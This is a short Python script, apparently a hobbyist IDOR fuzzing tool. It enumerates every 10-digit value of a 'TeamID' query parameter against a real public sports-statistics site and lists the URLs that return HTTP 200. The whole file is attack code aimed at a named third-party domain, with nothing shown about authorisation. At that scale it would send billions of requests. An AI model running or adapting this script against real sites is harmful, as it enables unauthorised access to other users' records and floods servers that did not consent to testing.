import requests

def idor_fuzzing(base_url, parameter, value_length):
    successful_urls = []

    for value in range(10**(value_length - 1), 10**value_length):
        query_string = f"{base_url}?{parameter}={value}"
        try:
            response = requests.get(query_string)
            if response.status_code == 200:
                successful_urls.append(query_string)
            else:
                print(f"Failed with status code: {response.status_code}")
        except requests.RequestException as e:
            print(f"Error: {e}")

    # Print all successful URLs at the end
    if successful_urls:
        print("\nSuccessful URLs:")
        for url in successful_urls:
            print(url)
    else:
        print("\nNo successful URLs found.")

if __name__ == "__main__":
    base_url = "https://www.nba.com/stats/quicklinks"
    parameter = "TeamID"
    value_length = 10

    idor_fuzzing(base_url, parameter, value_length)